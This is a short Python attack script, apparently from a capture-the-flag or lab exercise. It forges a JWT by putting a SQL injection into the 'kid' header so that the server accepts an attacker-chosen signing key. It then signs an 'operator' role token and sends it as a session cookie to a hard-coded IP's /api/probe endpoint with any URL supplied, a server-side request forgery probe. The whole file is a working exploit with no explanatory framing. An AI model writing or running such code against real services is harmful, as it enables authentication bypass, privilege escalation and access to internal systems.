import base64, hmac, hashlib, json, time, urllib.request, urllib.error, sys
B = "http://20.207.193.56:8796"
KEY = b"mykey42"
KID = "' UNION SELECT 'mykey42' -- "
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def token(role="operator", email="agent72@example.com"):
    h = b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":KID},separators=(",",":")).encode())
    p = b64u(json.dumps({"email":email,"role":role,"exp":int(time.time())+86400},separators=(",",":")).encode())
    sig = b64u(hmac.new(KEY, f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"
def probe(url, tok=None):
    tok = tok or token()
    req = urllib.request.Request(B + "/api/probe", data=json.dumps({"url": url}).encode(),
        headers={"Content-Type":"application/json","Cookie": f"ct_session={tok}"})
    try:
        with urllib.request.urlopen(req, timeout=30) as r: return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e: return e.code, e.read().decode(errors="replace")
    except Exception as e: return -1, str(e)[:200]
if __name__ == "__main__":
    st, body = probe(sys.argv[1])
    print("STATUS", st)
    print(body)
